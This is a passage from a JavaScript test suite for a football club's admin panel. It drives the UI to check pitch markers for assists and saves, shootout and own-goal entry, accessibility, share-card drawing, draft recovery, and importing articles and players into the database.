        await PR.settle(ctx5);
        await PR.settle(ctx5);
        const d5 = ctx5.doc.querySelector('.cpp');
        const also = d5 && d5.querySelector('.cpp__also');
        check('opening the assist picker draws where the goal was struck from',
          !!also && /translate\(70 42\.00\)/.test(also.getAttribute('transform') || ''),
          also ? also.getAttribute('transform') : 'no companion');
        /* AND IT IS THE OTHER MARK, not a second copy of this one. The whole
           point of the vocabulary is that a reader can tell the pass from the
           shot at a glance; two hollow rings would be worse than one. */
        check('the companion is drawn as a goal while the live mark is an assist',
          !!also && !!also.querySelector('.cpp__pin')
            && !!d5.querySelector('.cpp__mark .cpp__halo.is-hollow')
            && !d5.querySelector('.cpp__mark .cpp__pin'),
          also ? `companion pin ${!!also.querySelector('.cpp__pin')},`
            + ` live hollow ${!!d5.querySelector('.cpp__mark .cpp__halo.is-hollow')}`
            : 'no companion');
        /* THE HAIRLINE FOLLOWS THE MARKER. A line drawn once at render and
           left behind would point at where the pass used to be the moment
           somebody moved it, which is a drawing that lies rather than one
           that is missing. */
        if (d5) {
          const f5 = d5.querySelector('.cpp__svg');
          const k5 = new PR.DomEvent('keydown', { bubbles: true });
          k5.key = 'ArrowUp';
          f5.dispatchEvent(k5);
          await PR.settle(ctx5);
          const ln = d5.querySelector('[data-link]');
          const at = (n) => ln && String(ln.getAttribute(n));
          check('the hairline runs from the companion to wherever the marker now is',
            !!ln && ln.getAttribute('hidden') == null
              && at('x1') === '70' && at('y1') === '42.00'
              && at('x2') === '20' && at('y2') === '54.60',
            ln ? `${at('x1')},${at('y1')} -> ${at('x2')},${at('y2')}` : 'no line');
          /* And clearing the mark takes the line with it: a hairline left
             behind would run from the companion to the top-left corner. */
          const clr = d5.querySelector('[data-cpp-clear]');
          if (clr) {
            PR.click(clr);
            await PR.settle(ctx5);
            check('clearing the mark takes the hairline with it',
              !!ln && ln.getAttribute('hidden') != null,
              ln ? String(ln.getAttribute('hidden')) : 'no line');
          }
        }
        const back5 = ctx5.doc.querySelector('.cpp');
        if (back5) back5.remove();
      }
      /* THE NEGATIVE HALF. */
      const aBtn1 = c5[1] && c5[1].querySelector('[data-g-mark="a"]');
      if (aBtn1) {
        PR.click(aBtn1);
        await PR.settle(ctx5);
        await PR.settle(ctx5);
        const d6 = ctx5.doc.querySelector('.cpp');
        check('an assist whose goal is unmarked draws no companion at all',
          !!d6 && !d6.querySelector('.cpp__also') && !d6.querySelector('[data-link]'),
          d6 ? `also ${!!d6.querySelector('.cpp__also')},`
            + ` line ${!!d6.querySelector('[data-link]')}` : 'nothing opened');
      }
    }

    /* MARKING A SAVE, RENDERED AND DRIVEN.
       The other end of the same record. Two things are worth driving rather
       than grepping, and neither is "does the button exist".

       The first is that the LIST is not in the match editor. It is in
       `control-pitch.js`, fetched on the press, because that editor is the
       most-opened chunk in the panel and a field most matches never carry
       must not be a download every match pays for. So the screen has to say
       how many are marked with nothing downloaded at all, and the editor has
       to arrive when somebody asks for it.

       The second is that a save goes in DEFENDING. There is no way to see
       that from the markup, so the check is the one fact that follows from
       it: the point the picker gives is written through unchanged. */
    {
      const withSave = {
        ...chosen,
        data: { ...chosen.data, keeper: 28, saves: 5, saveSpots: [{ x: 44, y: 7, minute: 31 }] },
      };
      const ctx4 = PR.boot({
        rows: { ...rows, matches: rows.matches.map((m) => (m.key === chosen.key ? withSave : m)) },
      });
      const r4 = await PR.openPanel(ctx4, 'results');
      const tr4 = r4.body.querySelectorAll('tr[data-key]')
        .filter((t) => t.getAttribute('data-key') === chosen.key)[0];
      PR.click(tr4.querySelector('[data-edit]'));
      await PR.settle(ctx4);
      PR.flushMutations(ctx4.doc.body);
      await PR.settle(ctx4);
      const m4 = ctx4.doc.querySelector('.modal-backdrop');
      const host = m4 && m4.querySelector('[data-saves]');
      check('a match with marked saves says how many, before anything is fetched',
        !!host && /1 save is marked/.test(host.textContent)
          && !host.querySelector('[data-svrow]'),
        host ? host.textContent.slice(0, 80) : 'no host');
      const open4 = host && host.querySelector('[data-sv-open]');
      check('and the button offers to edit them rather than to start',
        !!open4 && /Edit them/.test(open4.textContent), open4 ? open4.textContent : 'no button');
      if (open4) {
        PR.click(open4);
        await PR.settle(ctx4);
        await PR.settle(ctx4);
        const rowsSv = host.querySelectorAll('[data-svrow]');
        check('pressing it fetches the pitch chunk, which brings the list with it',
          rowsSv.length === 1 && !!rowsSv[0].querySelector('[data-sv-mark]'),
          `${rowsSv.length} rows`);
        /* The minute is a fact about the save and was reaching nobody while
           it lived only in the DOM: any other row being added repaints the
           list and takes it away. */
        const min = rowsSv[0] && rowsSv[0].querySelector('[data-sv-min]');
        check('the stored minute comes back in its own field',
          !!min && String(min.value) === '31', min ? String(min.value) : 'no field');
        /* Marking another one, through the picker the club actually uses. */
        const add = host.querySelector('[data-sv-add]');
        if (add) {
          PR.click(add);
          await PR.settle(ctx4);
          const dlg4 = ctx4.doc.querySelector('.cpp');
          check('marking another save opens the same pitch',
            !!dlg4 && !!dlg4.querySelector('.cpp__svg'), dlg4 ? 'open' : 'nothing opened');
          if (dlg4) {
            /* AND THE SAVE PICKER IS THE OTHER WAY ROUND, which is the
               whole reason the labels come from the caller rather than being
               drawn once in the chunk: the same pitch, the same coordinates,
               and "the six-yard box" means his own on this one and the
               opponents' on the goal map. */
            check('a save is marked with a cross, not a third filled disc',
              !!dlg4.querySelector('.cpp__mark .cpp__x')
                && !dlg4.querySelector('.cpp__mark .cpp__pin'),
              'a cross');
            const sends = Array.from(dlg4.querySelectorAll('.cpp__end'))
              .map((t) => t.textContent.trim());
            check('the save picker names the defended goal at the top instead',
              sends.length === 2 && /defend/i.test(sends[0] || '')
                && /attack/i.test(sends[1] || ''),
              JSON.stringify(sends));
            const fld = dlg4.querySelector('.cpp__svg');
            const ev4 = new PR.DomEvent('keydown', { bubbles: true });
            ev4.key = 'ArrowUp';
            fld.dispatchEvent(ev4);
            await PR.settle(ctx4);
            /* Closing must not add it a SECOND time. The picker reports a
               point as it moves and again on the way out would be the fault
               that put eight assists on a two-goal match: one press, one
               row, and the close is the realistic way somebody leaves. */
            const added = host.querySelectorAll('[data-svrow]').length;
            const done = dlg4.querySelector('[data-cpp-close]');
            check('the dialog has a way out that is not the escape key',
              !!done, 'Done');
            if (done) { PR.click(done); await PR.settle(ctx4); }
            check('and a point marked there becomes one row, not two',
              added === 2 && host.querySelectorAll('[data-svrow]').length === 2,
              `${added} on the press, ${host.querySelectorAll('[data-svrow]').length} after closing`);
          }
        }
        /* THE PROBE IS THE REMOVE, because the half that silently fails is
           the index: every row carries its own place in the array and taking
           the first of two must leave the second, not renumber it away. */
        const drop = host.querySelector('[data-sv-drop]');
        if (drop) {
          PR.click(drop);
          await PR.settle(ctx4);
          const left = host.querySelectorAll('[data-svrow]');
          check('removing one save leaves the others, renumbered from nought',
            left.length >= 1 && left[0].getAttribute('data-svrow') === '0',
            `${left.length} left, first is ${left[0] && left[0].getAttribute('data-svrow')}`);
        }
        /* AND THE WHOLE POINT: it reaches the record. Everything above is a
           screen, and a screen that paints rows it never writes is this
           panel's recurring fault with the pieces in a different order. The
           editor holds a COPY, so nothing here is saved until Save is. */
        const saveBtn = m4.querySelector('[data-save]');
        if (saveBtn) {
          PR.click(saveBtn);
          await PR.settle(ctx4);
          await PR.settle(ctx4);
          const wroteSv = ctx4.store.writes
            .filter((x) => x.op === 'upsert' && x.t === 'matches' && x.d);
          const spots = (wroteSv[0] || {}).d ? (wroteSv[0].d.saveSpots || []) : [];
          /* IT HAS TO BE THE POINT SOMEBODY JUST MARKED, not a count. The
             editor writes the rest of the record back untouched, so a stored
             `saveSpots` passes straight through a writer that has been
             deleted - and with the first row removed and one added the counts
             coincide at one. The check that bites is the coordinates: the
             stored point was {x: 44, y: 7} and the row left on screen is the
             new one, so a record still holding 44/7 is the probe going green
             on nothing having happened. */
          const onlySpot = spots[0] || {};
          check('the marked saves are written onto the match record',
            spots.length === host.querySelectorAll('[data-svrow]').length && spots.length === 1
              && typeof onlySpot.x === 'number' && typeof onlySpot.y === 'number'
              && !(onlySpot.x === 44 && onlySpot.y === 7),
            `${wroteSv.length} writes, ${spots.length} points: ${JSON.stringify(spots)}`);
          /* A minute nobody typed is left OFF rather than stored empty, the
             rule the approach axes already follow, so a record carries only
             what somebody actually answered. */
          check('a save with no minute carries no minute',
            spots.every((s) => !('minute' in s) || typeof s.minute === 'number'),
            JSON.stringify(spots));
        }
      }
    }

    /* THE SHOOTOUT, RENDERED. The record could not hold one and the form
       said so in a note, so the club could enter a 0-0 and nothing else of
       an afternoon decided on penalties. Driven rather than grepped: the box
       is hidden until the result IS a penalty tie, and a stored shootout has
       to come back on the right side of the dialog - stored by side like the
       scoreline, so an away tie's figures are the other way round and a form
       that ignored that would show the opponent's count as the club's. */
    {
      const box = modal.querySelector('[data-pensbox]');
      check('the match editor asks for the shootout', !!box
        && !!modal.querySelector('#m-pus') && !!modal.querySelector('#m-pthem'));
      const kindSel = modal.querySelector('#m-kind');
      /* The record opened here is an ordinary score by construction above,
         so "shut" is a fact about the form rather than about whichever match
         the club saved last. */
      check('and keeps it hidden until the tie was decided on one',
        !!box && box.hidden === true && !!kindSel && (chosen.data.kind || 'score') === 'score',
        box ? `hidden=${box.hidden}, kind=${chosen.data.kind || 'score'}` : 'no box');
      if (kindSel && box) {
        PR.type(kindSel, 'penalty');
        await PR.settle(ctx);
        check('and shows it the moment the result says penalties',
          box.hidden === false, `hidden=${box.hidden}`);
      }
      const ctx3 = PR.boot({
        rows: {
          ...rows,
          matches: rows.matches.map((m) => (m.key === chosen.key
            ? { ...m, data: { ...m.data, kind: 'penalty', hs: 1, as: 1, phs: 5, pas: 3 } } : m)),
        },
      });
      const r3 = await PR.openPanel(ctx3, 'results');
      const tr3 = r3.body.querySelectorAll('tr[data-key]')
        .filter((t) => t.getAttribute('data-key') === chosen.key)[0];
      if (tr3) {
        PR.click(tr3.querySelector('[data-edit]'));
        await PR.settle(ctx3);
        PR.flushMutations(ctx3.doc.body);
        await PR.settle(ctx3);
        const m3 = ctx3.doc.querySelector('.modal-backdrop');
        const val = (id) => {
          const el = m3 && m3.querySelector('#' + id);
          return el ? String(el.getAttribute('value') || el.value || '') : '';
        };
        /* Worked out from the record rather than written down, so the check
           discriminates: 5 and 3 are the HOME and AWAY counts, and the club
           is one of the two. */
        const weAreHome = /Sue.s Angels/i.test(String(chosen.data.home || ''));
        check('a stored shootout comes back on the club\u2019s own side of the dialog',
          val('m-pus') === (weAreHome ? '5' : '3')
            && val('m-pthem') === (weAreHome ? '3' : '5'),
          `${val('m-pus')}-${val('m-pthem')}, home=${weAreHome}`);
        const box3 = m3 && m3.querySelector('[data-pensbox]');
        check('and the box is open, because the record says it was a penalty tie',
          !!box3 && box3.hidden === false);
      }
    }

    /* AN OWN GOAL, CHOSEN AND STILL THERE. The flag lived only in memory for
       a while: the dropdown set it, the card repainted from it, and the save
       left it out, so the club chose Own goal and the record kept a goal with
       no scorer and nothing saying why - which the site read correctly and
       the form did not, showing an empty scorer on the way back in. Driven
       here through the shipped change handler rather than grepped for: choose
       it, and ask the repainted card what it says. */
    const g0 = modal.querySelector('[data-g-num]');
    if (g0) {
      PR.type(g0, 'og');
      await PR.settle(ctx);
      const card = ctx.doc.querySelector('.gcard');
      const who = card && card.querySelector('[data-g-num]');
      const sel = who && who.querySelectorAll('option')
        .filter((o) => o.getAttribute('selected') != null || o.selected)
        .map((o) => o.getAttribute('value'));
      check('an own goal chosen on a goal card is still chosen after the repaint',
        !!sel && sel.includes('og'), `selected: ${(sel || []).join(',') || 'nothing'}`);
      /* And it carries none of the detail, because every part of it is a fact
         about the side that put the ball in. */
      check('an own goal card offers no detail of a shot this club did not take',
        !!card && card.querySelectorAll('[data-g-body],[data-g-zone],[data-g-sit]').length === 0,
        `${card ? card.querySelectorAll('[data-g-body],[data-g-zone],[data-g-sit]').length : '-'} shot controls`);
      /* BUT WHOEVER FORCED IT IS OURS. How it was struck belongs to the side
         that put it in; the cross nobody else touched was played by this club,
         and is the one part of an own goal that is ours to record. */
      check('an own goal card still asks who forced it',
        !!card && card.querySelectorAll('[data-g-anum]').length === 1,
        `${card ? card.querySelectorAll('[data-g-anum]').length : '-'} assist pickers`);
      check('and the own goal card labels that person as having forced it, not made it',
        !!card && /forced by/i.test(card.textContent) && !/made by/i.test(card.textContent),
        card ? card.textContent.replace(/\s+/g, ' ').slice(0, 120) : '-');
    }

    /* The sheet BUILDERS are the other ring: they must offer the whole club,
       or an eleven could never be picked in the first place. */
    const builders = modal.querySelectorAll('[data-add]');
    check('the pickers that build the sheet still offer the whole club',
      builders.some((s) => opts(s) > sheetSize),
      builders.map(opts).join(','));

    /* A dialog is not inside the panel body, so its hints are reached by the
       MutationObserver on body's direct children and by nothing else. */
    const dFields = modal.querySelectorAll('input,select,textarea');
    const described = dFields.filter((f) => f.getAttribute('aria-describedby')).length;
    check('the match editor\'s own hints reach a screen reader too',
      described >= 8, `${described} of ${dFields.length} fields described`);

    /* A CLASS THAT MEANS WHAT IT SAYS. `field__hint` is a note about a
       control; `cp-note` is a note about a section. Three notes in this
       editor claimed the first while describing a whole block - the trialist
       panel, the substitutions list, and a status line beside a button - so
       "every field hint is announced" was true only because those three were
       never going to be announced by anything. */
    const strayHints = modal.querySelectorAll('.field__hint').filter((h) => {
      const prev = h.previousElementSibling;
      return !(prev && (['input', 'select', 'textarea'].includes(prev.localName)
        || (prev.localName === 'label' && prev.querySelector('input,select,textarea'))
        /* A BUTTON THAT OPENS A PICKER IS A CONTROL. The pitch marker is a
           field whose widget happens to be a dialog, and it names its own
           hint, which is what tells it apart from the three block-level notes
           this check exists for: none of those pointed at anything. */
        || (prev.localName === 'button' && prev.getAttribute('aria-describedby') === h.id)
        || prev.classList.contains('field__hint')));
    });
    check('every field hint in the match editor is beside a field',
      strayHints.length === 0,
      strayHints.map((h) => h.textContent.slice(0, 50)).join(' | '));

    /* The notes field carries an explanation AND a live gauge saying how much
       has been written. aria-describedby takes a list, and until it was given
       one the half that changes as you type reached nobody. */
    const multi = dFields.filter((f) => (f.getAttribute('aria-describedby') || '').split(' ').filter(Boolean).length > 1);
    check('a field with two notes beside it is announced with both',
      multi.length >= 1, `${multi.length} fields carry more than one description`);

    /* Each row's dropdowns are walked forward through the substitution list,
       so you can only take off somebody who is on the pitch. */
    const off = modal.querySelectorAll('[data-sub-off]').map(opts);
    const on = modal.querySelectorAll('[data-sub-on]').map(opts);
    if (off.length > 1) {
      check('a substitution can only take off somebody who is on the pitch',
        off.every((n, i) => i === 0 || n >= off[i - 1]) && on.every((n, i) => i === 0 || n <= on[i - 1]),
        `off ${off.join(',')} on ${on.join(',')}`);
    }
  }

  if (modal) scanA11y(modal, 'match editor');
  check('every control in the panel has a name a screen reader can read',
    a11y.unnamed.length === 0, a11y.unnamed.slice(0, 5).join(' | '));
  check('no button or link in the panel is announced as unlabelled',
    a11y.anon.length === 0, a11y.anon.slice(0, 3).join(' | '));
  check('every aria reference in the panel points at an element that is there',
    a11y.dangling.length === 0, a11y.dangling.slice(0, 5).join(' | '));
  check('every table header in the panel says which way it heads', a11y.noScope === 0,
    `${a11y.noScope} without scope`);
  check('nothing in the panel jumps the tab order', a11y.posTab === 0);
  check('no image in the panel is missing its alt attribute entirely',
    a11y.noAlt.length === 0, a11y.noAlt.slice(0, 3).join(', '));

  /* ---------------------------------------------------------------------
     5b. SAVING A MATCH DRAWS ITS SHARE PICTURE.

     This was the last step in publishing that only a person could take. The
     build draws the cards, but the DEPLOY cannot: Vercel has no browser, so
     `npm run covers` runs on a laptop or not at all, and a result published
     from the panel shared the generic club image until somebody remembered.
     A step somebody has to remember is another way of saying it does not
     happen.

     Driven for real, because the wiring is the whole thing: press Save on a
     match with no cover and the covers chunk must be fetched, something must
     actually be drawn, and a cover must be written back onto the record. The
     canvas is a recorder (see dom.mjs) - it counts drawing calls and cannot
     make a picture, which is exactly the question worth asking here. */
  {
    const cctx = PR.boot({ rows, canvas: true });
    const cres = await PR.openPanel(cctx, 'results');
    let opened = null;
    for (const tr of cres.body.querySelectorAll('tr[data-key]')) {
      const m = rows.matches.find((x) => x.key === tr.getAttribute('data-key'));
      if (m && !(m.data || {}).cover && (m.data.starters || []).length >= 11) {
        PR.click(tr.querySelector('[data-edit]'));
        await PR.settle(cctx);
        PR.flushMutations(cctx.doc.body);
        await PR.settle(cctx);
        opened = cctx.doc.querySelector('.modal-backdrop');
        break;
      }
    }
    check('a match with no share picture can be opened', !!opened);
    if (opened) {
      cctx.store.writes.length = 0;
      PR.click(opened.querySelector('[data-save]'));
      await PR.settle(cctx);
      await PR.settle(cctx);
      const w = cctx.store.writes;
      const drew = cctx.win.canvasLog();
      check('saving a match draws something on a canvas', drew.calls.length > 20,
        `${drew.calls.length} drawing calls`);
      check('the drawn card carries the scoreline it is a card of',
        drew.text.some((t) => /\d\s*-\s*\d|W\/O/.test(t)), drew.text.slice(0, 6).join(' | '));
      check('the drawn card is uploaded', w.some((x) => x.op === 'upload'));
      /* THE POINT OF ALL OF IT: the record comes back with a cover on it, so
         the next publish ships a real card and nobody had to run anything. */
      const wrote = w.filter((x) => x.op === 'upsert' && x.t === 'matches');
      check('the cover is written back onto the match record',
        wrote.some((x) => !!(x.d || {}).cover),
        `${wrote.length} match writes, none carrying a cover`);
      /* And the save itself is still a save: the picture is worth less than
         the result and must never be what a failure is reported about. */
      check('the match itself was saved first', wrote.length >= 2 || (wrote[0] && wrote[0].d),
        `${wrote.length} writes`);
    }
  }

  /* ---------------------------------------------------------------------
     5c. EVERY ELEMENT THE PANEL DRAWS IS STYLED BY SOMETHING.

     This DOM has no cascade and refuses getComputedStyle rather than
     inventing one, which is the honest thing to do and leaves a real gap: a
     screen can render perfectly correct markup and look like nothing. An
     element no rule reaches is the part of that gap that can be closed
     without a cascade, and it is not hypothetical - `cp-chip` and its three
     modifiers were defined nowhere, so matchday's readiness column showed
     bare text where every other screen shows a coloured pill.

     ASKED WITH THE SELECTOR ENGINE, NOT WITH A GREP. The first version asked
     whether each class NAME appeared in a sheet, which is a different and
     much worse question: it cannot see `.gl-fix img` or `.cp-list > li`, so
     an element styled by a descendant selector reads as unstyled. Over the
     public pages that version returned 118 and a browser returns zero -
     every one a false positive. The DOM has a real matcher, so this uses it,
     and falls back to the name test only for selectors the engine refuses,
     which keeps a refusal from being reported as a defect.

     control.html loads sa.css and control.css, so both count. */
  {
    const sheets = ['sa.css', 'control.css']
      .map((f) => fs.readFileSync(path.join(ROOT, f), 'utf8')).join('\n');
    const { selectors, names, skipped } = cssSelectors(sheets);
    const orphan = new Map();
    const uctx = PR.boot({ rows });
    for (const k of keys) {
      const r = await PR.openPanel(uctx, k);
      for (const el of r.body.querySelectorAll('*')) {
        const cls = (el.getAttribute('class') || '').split(/\s+/).filter(Boolean);
        if (!cls.length) continue;
        if (selectors.some((sel) => { try { return el.matches(sel); } catch { return false; } })) continue;
        /* Nothing the engine could parse reaches it. Before calling that a
           defect, accept a bare name match, because a selector this DOM
           cannot parse is unknown rather than absent. */
        if (cls.some((c) => names.has(c))) continue;
        cls.forEach((c) => orphan.set(c, (orphan.get(c) || 0) + 1));
      }
    }
    check('every element the panel draws is reached by some rule',
      orphan.size === 0,
      [...orphan].map(([c, n]) => `${c} x${n}`).join(', '));
    /* The check's own coverage, said out loud: a matcher that quietly refused
       most of the sheet would pass everything and look like a clean result. */
    check('the selector engine understands most of the panel stylesheet',
      skipped / (selectors.length + skipped) < 0.25,
      `${skipped} of ${selectors.length + skipped} selectors could not be parsed`);
  }

  /* ---------------------------------------------------------------------
     6. WHAT WAS TYPED SURVIVES. Driven end to end: type into a real field,
     let the debounce fire, re-open the screen, take the offer back. */
  const dctx = PR.boot({ rows });
  await PR.openPanel(dctx, 'fixtures');
  const opp = dctx.doc.querySelector('#fx-opp');
  check('the fixtures screen has the field the draft test types into', !!opp);
  if (opp) {
    PR.type(opp, 'Testing Draft FC');
    await new Promise((r) => setTimeout(r, 600));
    await PR.settle(dctx);
    const stored = dctx.win.localStorage.getItem('sa-cp-drafts');
    check('typing into a screen stores a draft of it',
      !!stored && JSON.stringify(JSON.parse(stored)).includes('Testing Draft FC'));
    check('typing marks the screen as having unsaved work',
      dctx.doc.documentElement.classList.contains('is-dirty'));
    const again = await PR.openPanel(dctx, 'fixtures');
    const bar = again.body.querySelector('[data-draft-restore]');
    check('the draft is OFFERED back on the way in, not applied', !!bar
      && dctx.doc.querySelector('#fx-opp').value !== 'Testing Draft FC');
    if (bar) {
      PR.click(bar);
      await PR.settle(dctx);
      check('taking the offer puts the typing back',
        dctx.doc.querySelector('#fx-opp').value === 'Testing Draft FC');
    }
  }

  /* A safety net that throws is worse than no safety net. */
  let survived = true;
  try {
    const fctx = PR.boot({ rows, localStorage: PR.fullStorage() });
    await PR.openPanel(fctx, 'fixtures');
    const f = fctx.doc.querySelector('#fx-opp');
    if (f) { PR.type(f, 'x'); await new Promise((r) => setTimeout(r, 600)); await PR.settle(fctx); }
    survived = !!fctx.doc.querySelector('#panel-fixtures [data-panel-body]').innerHTML.length;
  } catch (e) { survived = false; }
  check('a full localStorage cannot take the panel down', survived);

  /* ---------------------------------------------------------------------
     7. RENDER REPLACES THE BODY, IT DOES NOT EMPTY IT. Modules attach their
     listeners to that element and rely on bubbling, so emptying it leaves the
     listeners behind and every refresh adds another copy: two renders in, one
     click saved twice, and saving refreshes.

     Counted as LISTENERS, not as writes. Writes were the obvious instrument
     and the wrong one - the add button validates before it saves, so one
     click writes nothing whether the listeners stacked or not, and the check
     passed for a reason that had nothing to do with what it was guarding.
     The mutation probe is what said so. */
  const rctx = PR.boot({ rows });
  await PR.openPanel(rctx, 'fixtures');
  await PR.openPanel(rctx, 'fixtures');
  await PR.openPanel(rctx, 'fixtures');
  const rbody = rctx.doc.querySelector('#panel-fixtures [data-panel-body]');
  let stacked = 0;
  rbody._listeners.forEach((a) => { stacked += a.length; });
  check('re-opening a screen does not stack another copy of its listeners',
    stacked <= 2, `${stacked} listeners on the body after three renders`);

  /* ==========================================================================
     ADOPTING AN ARTICLE THE SITE PUBLISHES FROM CODE

     An article in articles-extra.json is on the website and editable by
     nobody: an anonymous INSERT into `articles` is refused by row-level
     security. The club is signed in on this screen, so their session can write
     what the key cannot, and the offer is what turns a committed piece into
     ordinary content they own. Both halves are asserted, because an import
     banner that will not go away once the row exists is worse than none. */
  {
    const FILE_ARTICLE = [{
      key: 'art-file-1',
      data: { id: 'art-file-1', title: 'A committed piece', cat: 'News',
        date: '05 Sep 2026', lede: 'One two three four five.', sortISO: '2026-09-05T10:00:00Z' },
    }];
    const serveFile = () => Promise.resolve({
      ok: true, json: () => Promise.resolve(FILE_ARTICLE),
    });

    const offerCtx = PR.boot({ rows: { ...rows, articles: [] }, fetch: serveFile });
    const offered = await PR.openPanel(offerCtx, 'news');
    const oText = offered.body.textContent.replace(/\s+/g, ' ');
    check('an article the site publishes from code is offered for import',
      /not in the database yet/.test(oText) && /A committed piece/.test(oText)
        && !!offered.body.querySelector('[data-import-articles]'),
      oText.slice(0, 200));

    /* AND THE OFFER GOES AWAY once the club owns it. Matched on the title,
       which is what the site slugs on and what the club would recognise. */
    const ownedCtx = PR.boot({
      rows: { ...rows, articles: [{ key: 'stored-1', data: { ...FILE_ARTICLE[0].data, id: 'stored-1' } }] },
      fetch: serveFile,
    });
    const owned = await PR.openPanel(ownedCtx, 'news');
    check('once the club owns it the import offer disappears',
      !/not in the database yet/.test(owned.body.textContent)
        && !owned.body.querySelector('[data-import-articles]'),
      owned.body.textContent.replace(/\s+/g, ' ').slice(0, 160));

    /* Pressing it writes the article through the club's own session. */
    const btn = offered.body.querySelector('[data-import-articles]');
    if (btn) {
      const before = offerCtx.store.writes.length;
      btn.click();
      for (let i = 0; i < 80; i += 1) await Promise.resolve();
      const wrote = offerCtx.store.writes.slice(before);
      check('importing writes the article to the articles table',
        wrote.length === 1 && wrote[0].t === 'articles'
          && wrote[0].d && wrote[0].d.title === 'A committed piece',
        JSON.stringify(wrote.map((w) => w.t + ':' + ((w.d || {}).title || ''))));
    }

    /* The screen must survive the file being unreachable, which is what a
       site that has never used articles-extra.json looks like. */
    const noFileCtx = PR.boot({ rows, fetch: () => Promise.reject(new Error('404')) });
    const noFile = await PR.openPanel(noFileCtx, 'news');
    check('with no baseline file the news screen draws normally',
      !/not in the database yet/.test(noFile.body.textContent) && noFile.html.length > 200,
      `${noFile.html.length} bytes`);
  }

  /* ==========================================================================
     ADOPTING A PLAYER THE SITE PUBLISHES FROM CODE

     src/data/player-additions.json puts a signing on the website that nobody
     can edit: an anonymous write to `player_photos` is refused with 42501.
     The club IS signed in on this screen, so their session writes what the
     key cannot - and until 10 December there was no button anywhere that did
     it. The screen read the live record, correctly answered "Not at the
     club", and the gap read as the panel being wrong about a real player.

     ASKED BY RENDERING AND CLICKING, never by grepping, because the fault
     this panel keeps having is a correct mechanism attached to nothing: one
     player dropdown of nine was the only filtered one, the field hints
     attached to nothing for weeks, and every point the club marked on a
     pitch was thrown away on save. Each had a check beside it asserting the
     mechanism existed. */
  {
    const seedAll = JSON.parse(
      fs.readFileSync(path.join(ROOT, 'control-seed.js'), 'utf8')
        .replace(/^window\.SA_SEED=/, '').trim().replace(/;$/, '')
    );
    const seedAdds = seedAll.playerAdditions || [];
    check('the build seeds the panel the players it is publishing from code',
      Array.isArray(seedAdds), 'SEED.playerAdditions must exist, even empty');
    /* THE REAL FILE IS THE SUBJECT WHERE IT HAS AN ENTRY, and crafted where
       it does not: an empty file is the resting state and a check that
       retires itself on it would go quiet on the day it matters. */
    const ADD = seedAdds.length ? seedAdds[0]
      : { num: 197, first: 'Crafted', last: 'Signing', position: 'Winger', season: '26/27', from: '2026-12-09' };
    const withRoster = (players) => {
      const ph = (rows.player_photos || []).slice();
      const at = ph.findIndex((r) => r.key === 'roster:s2627');
      const was = at > -1 ? ((ph[at].data || {}).players || []) : [];
      const row = {
        key: 'roster:s2627',
        data: { ...(at > -1 ? ph[at].data : {}), players: [...was, ...players] },
      };
      if (at > -1) ph[at] = row; else ph.push(row);
      return { ...rows, player_photos: ph };
    };
    const whole = `${ADD.first} ${ADD.last}`;
    /* The seed is patched through the transform hook the awaiting-result
       checks already use, rather than by a boot option of its own: the
       crafted negatives need a list the shipped file does not hold, and
       editing the shipped seed on the way in is how every other crafted
       state here is built. */
    const patchAdds = (list) => (src, file) => (file === 'control-seed.js'
      ? `${src};window.SA_SEED.playerAdditions=${JSON.stringify(list)};`
      : src);

    const offerCtx = PR.boot({ rows: seedAdds.length ? rows : withRoster([]), transform: patchAdds([ADD]) });
    const offer = await PR.openPanel(offerCtx, 'squad');
    const oText = offer.body.textContent.replace(/\s+/g, ' ');
    const btn = offer.body.querySelector('[data-import-players]');
    check('a player the site publishes from code is offered for import',
      /not in the database yet/.test(oText) && oText.includes(whole) && !!btn,
      oText.slice(0, 200));

    /* BOTH RECORDS, and this is the half that matters. Writing the roster
       alone publishes him as "Not at the club" - `statusIn` finds no entry
       for the season and `wasHere` finds no team sheet - which is the exact
       state the file exists downstream of, so an import that wrote one
       record would have reproduced the bug it is meant to end. */
    if (btn) {
      offerCtx.store.writes.length = 0;
      btn.click();
      for (let i = 0; i < 120; i += 1) await Promise.resolve();
      await PR.settle(offerCtx);
      const w = offerCtx.store.writes.filter((x) => x.op === 'upsert' && x.t === 'player_photos');
      const roster = w.filter((x) => x.k === 'roster:s2627').pop();
      const stat = w.filter((x) => x.k === 'roster:status').pop();
      check('importing writes him into the squad record',
        !!roster && ((roster.d || {}).players || [])
          .some((x) => `${x.first} ${x.last}` === whole),
        roster ? `${((roster.d || {}).players || []).length} players` : 'no roster write');
      /* The roster has no notion of a season or a signing date, so neither
         rides in that record: both go into the status row, which is where
         `signedOn()` reads the date from. */
      /* THE OUTCOME, NOT THE MECHANISM, and the difference bit on 24 December
         2026. The rule is that a status is written only where the season
         answers `absent`, because `absent` is the one answer nobody can type
         and so is the test for "the club has said nothing about him". Mennar
         Saleh was picked at 48 in the Haydons team sheet before anybody added
         him to the roster, so the archive now PROVES he was here, `wasHere`
         answers yes, the season no longer answers absent and the panel
         correctly writes no status at all. The check asserted the write and
         went red at the code behaving exactly as written down.

         So the real entry is asked what the club actually cares about - that
         adopting him leaves him at the club rather than Not at the club - and
         the branch that writes the row is asked of a CRAFTED signing below,
         because the real file has moved past that state and a check over it
         alone would quietly stop exercising the write. */
      const played = ((seedAll.namedIn || {})[String(ADD.num)] || []).includes(ADD.season);
      const wrote = !!(((stat || {}).d || {}).status || {})[String(ADD.num)];
      check('and after importing he is at the club rather than absent',
        played || wrote,
        played ? 'proven by a team sheet' : JSON.stringify(((stat || {}).d || {}).status || {}).slice(0, 160));
      check('and a status the archive already proves is not written a second time',
        !played || !wrote,
        'a man with a team sheet for the season needs no status row');
      check('and where one IS written it carries the day he signed',
        played || (!!stat && JSON.stringify((stat.d || {}).status || {}).includes(ADD.from)),
        stat ? 'date missing' : 'no status write');
      /* The roster record must not carry the two fields that belong to the
         status row, or the site would read a season off a squad entry. */
      const mine = roster && ((roster.d || {}).players || [])
        .filter((x) => `${x.first} ${x.last}` === whole)[0];
      check('the squad entry carries no season and no signing date of its own',
        !!mine && !('season' in mine) && !('from' in mine),
        mine ? JSON.stringify(mine) : 'not written');
    }

    /* THE WRITE BRANCH, ON A MAN THE ARCHIVE HAS NEVER SEEN. The real entry
       cannot reach it any more - he has a team sheet - and a check that only
       ever runs against the real file would have gone quiet on the day the
       club picked him, which is the same shape as every "correct mechanism
       attached to nothing" fault this panel has had. A number no match
       record holds is the state the file exists for: the club has signed
       him, the roster does not know, and nothing can prove he was here. */
    {
